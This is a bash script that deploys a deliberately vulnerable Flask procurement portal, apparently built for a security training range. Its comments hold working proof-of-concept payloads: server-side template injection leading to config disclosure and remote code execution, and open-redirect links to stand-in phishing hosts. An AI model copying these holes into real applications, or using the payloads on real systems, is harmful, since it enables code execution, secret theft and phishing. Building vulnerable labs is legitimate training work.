#!/usr/bin/env bash
# =============================================================================
# webappscript.sh — Internal Procurement Portal
# Set      : Magento Set
# Port     : 3000  (Apache2/Magento occupies 80)
# Service  : procurement.service
# Stack    : Python 3 / Flask / SQLite
#
# Vulnerabilities:
#   [Server-Side] Server-Side Template Injection (SSTI)
#     Endpoint : GET /quote/preview?template=
#     Vector   : The 'template' parameter is passed directly into Flask's
#                render_template_string(), which processes it as a live Jinja2
#                template. Jinja2 expressions in the input are executed on the
#                server — allowing config disclosure, file reads, and full RCE.
#     PoC:
#       /quote/preview?template={{7*7}}
#         → renders "49" (confirms SSTI)
#       /quote/preview?template={{config.items()}}
#         → dumps Flask app config including SECRET_KEY
#       /quote/preview?template={{''.__class__.__mro__[1].__subclasses__()}}
#         → enumerates all Python subclasses
#       RCE (find index of subprocess.Popen in subclasses first, then):
#       /quote/preview?template={{''.__class__.__mro__[1].__subclasses__()[N](['id'],stdout=-1).communicate()[0].decode()}}
#
#   [Client-Side] Open Redirect
#     Endpoint : GET /auth/login?next=
#     Vector   : After the (simulated) login form is submitted, the app
#                redirects the user to the value of the 'next' parameter
#                without any validation, allowlisting, or relative-URL check.
#                An attacker who tricks a user into visiting a crafted link
#                can redirect them to an external phishing site after "login".
#     PoC      : /auth/login?next=http://attacker.com/fake-portal
#                Send victim: http://intranet:3000/auth/login?next=http://evil.com
#                After submitting the form, victim is redirected to evil.com
# =============================================================================

set -euo pipefail

APP_NAME="procurement"
APP_PORT=3000
APP_DIR="/opt/${APP_NAME}"
SERVICE_FILE="/etc/systemd/system/${APP_NAME}.service"
LOG_FILE="/var/log/${APP_NAME}-setup.log"

exec > >(tee -a "${LOG_FILE}") 2>&1
echo "[$(date '+%F %T')] ===== ${APP_NAME} Setup Started ====="

[[ $EUID -ne 0 ]] && { echo "[ERROR] Run as root."; exit 1; }

export DEBIAN_FRONTEND=noninteractive
apt-get update -qq
apt-get install -y -qq python3 python3-pip
pip3 install flask -q

mkdir -p "${APP_DIR}/data"

cat > "${APP_DIR}/app.py" << 'PYAPP'
#!/usr/bin/env python3
"""Internal Procurement Portal — Purchase Request Management"""

import os, sqlite3
from flask import (Flask, request, render_template_string,
                   redirect, url_for, g, session)
from markupsafe import Markup

app          = Flask(__name__)
app.secret_key = 'procurement-insecure-secret-2024'
BASE_DIR     = os.path.dirname(os.path.abspath(__file__))
DB_PATH      = os.path.join(BASE_DIR, 'data', 'procurement.db')

# ── Database helpers ──────────────────────────────────────────────────────────
def get_db():
    db = getattr(g, '_db', None)
    if db is None:
        db = g._db = sqlite3.connect(DB_PATH)
        db.row_factory = sqlite3.Row
    return db

@app.teardown_appcontext
def close_db(e): getattr(g, '_db', None) and g._db.close()

def init_db():
    os.makedirs(os.path.dirname(DB_PATH), exist_ok=True)
    c = sqlite3.connect(DB_PATH)
    c.execute('''CREATE TABLE IF NOT EXISTS requests (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        ref TEXT, requester TEXT, department TEXT,
        vendor TEXT, description TEXT, amount REAL,
        status TEXT DEFAULT "pending",
        ts DATETIME DEFAULT CURRENT_TIMESTAMP)''')
    c.execute('''CREATE TABLE IF NOT EXISTS vendors (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        name TEXT, category TEXT, contact TEXT, approved INTEGER DEFAULT 1)''')
    if c.execute('SELECT COUNT(*) FROM requests').fetchone()[0] == 0:
        c.executemany('INSERT INTO requests(ref,requester,department,vendor,description,amount,status) VALUES(?,?,?,?,?,?,?)', [
            ('PR-2024-001', 'James Mitchell',  'IT Operations',  'Dell Technologies',    'PowerEdge R750 server — 2x Xeon Gold, 256GB RAM, 12TB NVMe',         14850.00, 'approved'),
            ('PR-2024-002', 'Sarah Holt',      'HR',             'LinkedIn Learning',    'Annual enterprise learning licences — 150 seats',                    7200.00,  'approved'),
            ('PR-2024-003', 'Marcus Lee',      'IT Operations',  'Cisco Systems',        'Catalyst 9300 48-port PoE switch + 5yr SmartNet',                    8400.00,  'pending'),
            ('PR-2024-004', 'Daniel Okafor',   'Finance',        'Refinitiv',            'Bloomberg Terminal annual subscription renewal',                     24000.00, 'pending'),
            ('PR-2024-005', 'Rachel Kim',      'Engineering',    'JetBrains',            'All Products Pack licence — 40 developer seats',                     6320.00,  'approved'),
            ('PR-2024-006', 'Tom Bradley',     'Security',       'CrowdStrike',          'Falcon Prevent + Insight EDR — 500 endpoints, 12 months',            31500.00, 'pending'),
            ('PR-2024-007', 'Claire Jensen',   'Management',     'Gartner',              'IT Leadership research subscription + advisory hours Q3/Q4',          9600.00,  'rejected'),
        ])
    if c.execute('SELECT COUNT(*) FROM vendors').fetchone()[0] == 0:
        c.executemany('INSERT INTO vendors(name,category,contact,approved) VALUES(?,?,?,?)', [
            ('Dell Technologies', 'Hardware',  'dell-corp@dell.com',        1),
            ('Cisco Systems',     'Network',   'enterprise@cisco.com',      1),
            ('CrowdStrike',       'Security',  'sales@crowdstrike.com',     1),
            ('JetBrains',         'Software',  'sales@jetbrains.com',       1),
            ('LinkedIn Learning', 'Training',  'enterprise@linkedin.com',   1),
            ('Refinitiv',         'Data',      'enterprise@refinitiv.com',  1),
        ])
    c.commit(); c.close()

# ── Base layout ───────────────────────────────────────────────────────────────
ACC = '#1d4ed8'

BASE = '''<!DOCTYPE html><html lang="en"><head>
<meta charset="UTF-8"><title>Procurement Portal | Corp Finance</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:Arial,sans-serif;background:#0d1117;color:#e6edf3;min-height:100vh}
.top{background:#161b22;padding:12px 24px;display:flex;align-items:center;
     justify-content:space-between;border-bottom:2px solid #1d4ed8}
.top h1{font-size:17px;color:#1d4ed8;letter-spacing:1px}
.top span{font-size:12px;color:#484f58}
nav{background:#161b22;padding:8px 24px;display:flex;gap:14px;border-bottom:1px solid #21262d}
nav a{color:#58a6ff;text-decoration:none;font-size:13px;padding:4px 10px;border-radius:3px}
nav a:hover{background:#1d4ed8;color:#fff}
.wrap{padding:22px;max-width:1150px;margin:0 auto}
.card{background:#161b22;border:1px solid #21262d;border-radius:5px;padding:18px;margin-bottom:18px}
.card h2{font-size:14px;color:#1d4ed8;margin-bottom:11px;border-bottom:1px solid #21262d;padding-bottom:7px}
table{width:100%;border-collapse:collapse;font-size:13px}
th{background:#0d1117;padding:7px 9px;text-align:left;color:#58a6ff}
td{padding:6px 9px;border-bottom:1px solid #21262d;vertical-align:top}
tr:hover td{background:#0d1117}
.b{padding:2px 7px;border-radius:3px;font-size:11px;font-weight:bold}
.pe{background:#1e3a5f;color:#60a5fa}.ap{background:#14532d;color:#4ade80}
.re{background:#450a0a;color:#f87171}
input,select,textarea{background:#0d1117;color:#e6edf3;border:1px solid #21262d;
  padding:7px;border-radius:4px;width:100%;font-size:13px;margin-top:3px}
button{background:#1d4ed8;color:#fff;border:none;padding:7px 16px;
       border-radius:4px;cursor:pointer;font-size:13px;margin-top:8px}
label{font-size:12px;color:#58a6ff;display:block;margin-top:10px}
pre{background:#0d1117;padding:12px;border-radius:4px;font-size:12px;
    white-space:pre-wrap;word-break:break-all;max-height:300px;overflow:auto;
    border:1px solid #21262d;margin-top:8px;color:#a5f3fc}
.amt{font-weight:bold;color:#4ade80}
.footer{text-align:center;padding:14px;color:#21262d;font-size:11px;
        border-top:1px solid #21262d;margin-top:18px}
a{color:#58a6ff}
</style></head><body>
<div class="top"><h1>&#9632; Internal Procurement Portal</h1>
<span>Corp Finance &bull; Purchase Management &bull; Confidential</span></div>
<nav>
  <a href="/">Requests</a>
  <a href="/requests/new">New Request</a>
  <a href="/vendors">Vendors</a>
  <a href="/quote/builder">Quote Builder</a>
  <a href="/auth/login">Login</a>
</nav>
<div class="wrap">BODY</div>
<div class="footer">Procurement Portal &mdash; Corp Finance &mdash; Internal Use Only</div>
</body></html>'''

def render(body): return BASE.replace('BODY', body)

def sta_badge(s):
    m = {'pending':'pe', 'approved':'ap', 'rejected':'re'}
    return f'<span class="b {m.get(s,"pe")}">{s}</span>'

# ── Routes ────────────────────────────────────────────────────────────────────
@app.route('/')
def index():
    reqs = get_db().execute('SELECT * FROM requests ORDER BY id DESC').fetchall()
    total_pending  = sum(1 for r in reqs if r['status'] == 'pending')
    total_approved = sum(1 for r in reqs if r['status'] == 'approved')
    total_value    = sum(r['amount'] for r in reqs if r['status'] in ('pending','approved'))
    rows = ''.join(
        f'<tr>'
        f'<td><a href="/requests/{r["id"]}">{r["ref"]}</a></td>'
        f'<td>{r["requester"]}</td>'
        f'<td>{r["department"]}</td>'
        f'<td>{r["vendor"]}</td>'
        f'<td class="amt">£{r["amount"]:,.2f}</td>'
        f'<td>{sta_badge(r["status"])}</td>'
        f'<td>{r["ts"][:10]}</td>'
        f'</tr>'
        for r in reqs
    )
    body = f'''
    <div class="card"><h2>Summary</h2>
    <table>
      <tr><th>Metric</th><th>Value</th></tr>
      <tr><td>Pending Requests</td><td><span class="b pe">{total_pending}</span></td></tr>
      <tr><td>Approved Requests</td><td><span class="b ap">{total_approved}</span></td></tr>
      <tr><td>Total Pipeline Value</td><td class="amt">£{total_value:,.2f}</td></tr>
    </table></div>
    <div class="card"><h2>All Purchase Requests</h2>
    <table><tr><th>Ref</th><th>Requester</th><th>Dept</th><th>Vendor</th>
    <th>Amount</th><th>Status</th><th>Date</th></tr>
    {rows}</table></div>'''
    return render(body)

@app.route('/requests/<int:rid>')
def view_request(rid):
    r = get_db().execute('SELECT * FROM requests WHERE id=?', (rid,)).fetchone()
    if not r: return redirect(url_for('index'))
    body = f'''<div class="card">
    <h2>{r["ref"]} — {r["description"][:60]}</h2>
    <table>
      <tr><td width="140"><b>Requester</b></td><td>{r["requester"]}</td></tr>
      <tr><td><b>Department</b></td><td>{r["department"]}</td></tr>
      <tr><td><b>Vendor</b></td><td>{r["vendor"]}</td></tr>
      <tr><td><b>Amount</b></td><td class="amt">£{r["amount"]:,.2f}</td></tr>
      <tr><td><b>Status</b></td><td>{sta_badge(r["status"])}</td></tr>
      <tr><td><b>Submitted</b></td><td>{r["ts"]}</td></tr>
    </table>
    <p style="margin-top:12px;font-size:12px;color:#58a6ff"><b>Description:</b></p>
    <pre>{r["description"]}</pre>
    </div>'''
    return render(body)

@app.route('/requests/new', methods=['GET','POST'])
def new_request():
    if request.method == 'POST':
        import random, string
        ref = 'PR-2024-' + ''.join(random.choices(string.digits, k=3))
        db  = get_db()
        db.execute(
            'INSERT INTO requests(ref,requester,department,vendor,description,amount) VALUES(?,?,?,?,?,?)',
            (ref,
             request.form.get('requester',''),
             request.form.get('department',''),
             request.form.get('vendor',''),
             request.form.get('description',''),
             float(request.form.get('amount', 0) or 0))
        )
        db.commit()
        return redirect(url_for('index'))
    vendors = get_db().execute('SELECT name FROM vendors WHERE approved=1 ORDER BY name').fetchall()
    opts    = ''.join(f'<option>{v["name"]}</option>' for v in vendors)
    body = f'''<div class="card"><h2>New Purchase Request</h2>
    <form method="POST" action="/requests/new">
      <label>Your Name</label>
      <input type="text" name="requester" placeholder="First Last" required>
      <label>Department</label>
      <select name="department">
        <option>IT Operations</option><option>Engineering</option>
        <option>Finance</option><option>HR</option>
        <option>Security</option><option>Management</option>
      </select>
      <label>Vendor</label>
      <select name="vendor">{opts}</select>
      <label>Amount (£)</label>
      <input type="number" name="amount" step="0.01" min="0" placeholder="0.00" required>
      <label>Description</label>
      <textarea name="description" rows="4" placeholder="Describe what is being purchased and the business justification..." required></textarea>
      <button type="submit">Submit Request</button>
    </form></div>'''
    return render(body)

@app.route('/vendors')
def vendors():
    vs = get_db().execute('SELECT * FROM vendors ORDER BY category,name').fetchall()
    rows = ''.join(
        f'<tr><td>{v["id"]}</td><td>{v["name"]}</td><td>{v["category"]}</td>'
        f'<td>{v["contact"]}</td>'
        f'<td><span class="b {"ap" if v["approved"] else "re"}">'
        f'{"approved" if v["approved"] else "blocked"}</span></td></tr>'
        for v in vs
    )
    body = f'''<div class="card"><h2>Approved Vendor Register ({len(vs)})</h2>
    <table><tr><th>ID</th><th>Vendor</th><th>Category</th>
    <th>Contact</th><th>Status</th></tr>
    {rows}</table></div>'''
    return render(body)

@app.route('/quote/builder')
def quote_builder():
    body = '''<div class="card"><h2>Quote Template Builder</h2>
    <p style="font-size:12px;color:#58a6ff;margin-bottom:10px">
      Build a custom quote template using Jinja2 syntax. Preview your template
      to see how it renders before saving.
    </p>
    <form method="GET" action="/quote/preview">
      <label>Template Content</label>
      <textarea name="template" rows="6" id="tmpl"
        placeholder="Enter template text... e.g. Hello {{requester}}, your quote total is {{amount}}"></textarea>
      <button type="submit">Preview Template</button>
    </form></div>'''
    return render(body)

@app.route('/quote/preview')
def quote_preview():
    # ----------------------------------------------------------------
    # VULNERABILITY: Server-Side Template Injection (SSTI)
    # The 'template' parameter is passed directly into render_template_string()
    # which executes it as a live Jinja2 template in the server's Python process.
    # There is no sandboxing, no blocklist, and no input validation.
    #
    # PoC — information disclosure:
    #   /quote/preview?template={{7*7}}
    #     → 49  (confirms expression evaluation)
    #   /quote/preview?template={{config.items()}}
    #     → dumps Flask config including SECRET_KEY
    #   /quote/preview?template={{request.environ}}
    #     → dumps WSGI environment including server internals
    #
    # PoC — file read:
    #   /quote/preview?template={{''.__class__.__mro__[1].__subclasses__()}}
    #     → enumerate all Python subclasses (find index of _io.FileIO or similar)
    #
    # PoC — Remote Code Execution:
    #   Step 1: find subprocess index N via subclasses enumeration above
    #   Step 2: /quote/preview?template=
    #     {{''.__class__.__mro__[1].__subclasses__()[N](['id'],stdout=-1).communicate()[0].decode()}}
    # ----------------------------------------------------------------
    template = request.args.get('template', '')
    try:
        rendered = render_template_string(template)
    except Exception as ex:
        rendered = f'Template error: {ex}'

    escaped_input = template.replace('<', '&lt;').replace('>', '&gt;')
    body = f'''
    <div class="card">
      <h2>Template Preview</h2>
      <p style="font-size:12px;color:#58a6ff;margin-bottom:8px">Input template:</p>
      <pre>{escaped_input}</pre>
      <p style="font-size:12px;color:#58a6ff;margin:10px 0 8px">Rendered output:</p>
      <pre>{rendered}</pre>
    </div>
    <div class="card"><h2>Edit Template</h2>
    <form method="GET" action="/quote/preview">
      <label>Template</label>
      <textarea name="template" rows="5">{escaped_input}</textarea>
      <button type="submit">Re-render</button>
    </form></div>'''
    return render(body)

@app.route('/auth/login', methods=['GET', 'POST'])
def login():
    # ----------------------------------------------------------------
    # VULNERABILITY: Open Redirect
    # The 'next' parameter is extracted from the query string and used
    # directly as the redirect target after form submission, with no
    # validation, no allowlist, and no relative-URL enforcement.
    #
    # An attacker crafts a link to this login page with a malicious 'next'
    # value and sends it to a victim. After the victim submits the form
    # (believing they are logging into a legitimate internal portal),
    # they are silently redirected to the attacker's phishing site.
    #
    # PoC:
    #   http://internal:3000/auth/login?next=http://attacker.com/fake-portal
    #   Send victim this URL → they submit login → land on attacker.com
    #
    # Impact: credential harvesting, session phishing, trust exploitation.
    # ----------------------------------------------------------------
    next_url = request.args.get('next', '/')
    error    = ''

    if request.method == 'POST':
        username = request.form.get('username', '')
        password = request.form.get('password', '')
        # Intentionally accepts any non-empty login (range does not need real auth)
        if username and password:
            session['user'] = username
            # Open redirect — next_url is not validated
            return redirect(next_url)
        else:
            error = 'Please enter both username and password.'

    error_html = f'<p style="color:#f87171;font-size:12px;margin-top:6px">{error}</p>' if error else ''
    body = f'''<div class="card" style="max-width:400px;margin:0 auto">
    <h2>Procurement Portal Login</h2>
    <form method="POST" action="/auth/login?next={next_url}">
      <label>Username</label>
      <input type="text" name="username" placeholder="corp.local username" required>
      <label>Password</label>
      <input type="password" name="password" placeholder="Password" required>
      {error_html}
      <button type="submit" style="width:100%;margin-top:14px">Sign In</button>
    </form>
    <p style="font-size:11px;color:#484f58;margin-top:10px;text-align:center">
      Single Sign-On via Corp AD &bull; Contact IT for access issues
    </p>
    </div>'''
    return render(body)

if __name__ == '__main__':
    init_db()
    app.run(host='0.0.0.0', port=3000, debug=False)
PYAPP

# ── Initialise DB ─────────────────────────────────────────────────────────────
python3 << 'INIT'
import sqlite3,os
DB='/opt/procurement/data/procurement.db'
os.makedirs(os.path.dirname(DB),exist_ok=True)
c=sqlite3.connect(DB)
c.execute('''CREATE TABLE IF NOT EXISTS requests(id INTEGER PRIMARY KEY AUTOINCREMENT,
ref TEXT,requester TEXT,department TEXT,vendor TEXT,description TEXT,amount REAL,
status TEXT DEFAULT "pending",ts DATETIME DEFAULT CURRENT_TIMESTAMP)''')
c.execute('''CREATE TABLE IF NOT EXISTS vendors(id INTEGER PRIMARY KEY AUTOINCREMENT,
name TEXT,category TEXT,contact TEXT,approved INTEGER DEFAULT 1)''')
if c.execute('SELECT COUNT(*) FROM requests').fetchone()[0]==0:
    c.executemany('INSERT INTO requests(ref,requester,department,vendor,description,amount,status) VALUES(?,?,?,?,?,?,?)',[
        ('PR-2024-001','James Mitchell','IT Operations','Dell Technologies','PowerEdge R750 server — 2x Xeon Gold 256GB RAM',14850.00,'approved'),
        ('PR-2024-002','Sarah Holt','HR','LinkedIn Learning','Annual enterprise learning — 150 seats',7200.00,'approved'),
        ('PR-2024-003','Marcus Lee','IT Operations','Cisco Systems','Catalyst 9300 48-port PoE switch + SmartNet',8400.00,'pending'),
        ('PR-2024-004','Daniel Okafor','Finance','Refinitiv','Bloomberg Terminal annual subscription renewal',24000.00,'pending'),
        ('PR-2024-005','Rachel Kim','Engineering','JetBrains','All Products Pack — 40 developer seats',6320.00,'approved'),
        ('PR-2024-006','Tom Bradley','Security','CrowdStrike','Falcon Prevent + Insight EDR — 500 endpoints',31500.00,'pending'),
        ('PR-2024-007','Claire Jensen','Management','Gartner','IT Leadership research subscription Q3/Q4',9600.00,'rejected')])
if c.execute('SELECT COUNT(*) FROM vendors').fetchone()[0]==0:
    c.executemany('INSERT INTO vendors(name,category,contact,approved) VALUES(?,?,?,?)',[
        ('Dell Technologies','Hardware','dell-corp@dell.com',1),
        ('Cisco Systems','Network','enterprise@cisco.com',1),
        ('CrowdStrike','Security','sales@crowdstrike.com',1),
        ('JetBrains','Software','sales@jetbrains.com',1),
        ('LinkedIn Learning','Training','enterprise@linkedin.com',1),
        ('Refinitiv','Data','enterprise@refinitiv.com',1)])
c.commit();c.close();print('[OK] Database initialised.')
INIT

chmod -R 755 "${APP_DIR}"; chown -R root:root "${APP_DIR}"

# ── Systemd unit ──────────────────────────────────────────────────────────────
cat > "${SERVICE_FILE}" << UNIT
[Unit]
Description=Corp Internal Procurement Portal
After=network.target
[Service]
Type=simple
WorkingDirectory=${APP_DIR}
ExecStart=/usr/bin/python3 ${APP_DIR}/app.py
Restart=on-failure
RestartSec=5
[Install]
WantedBy=multi-user.target
UNIT

systemctl daemon-reload
systemctl enable "${APP_NAME}.service" --quiet
systemctl start  "${APP_NAME}.service"
sleep 2

systemctl is-active --quiet "${APP_NAME}.service" && \
    echo -e "\n======================================================\n  SERVICE NAME : ${APP_NAME}.service\n  PORT         : ${APP_PORT}\n  STATUS       : $(systemctl is-active ${APP_NAME}.service)\n======================================================" || \
    { journalctl -u "${APP_NAME}.service" -n 15 --no-pager; exit 1; }
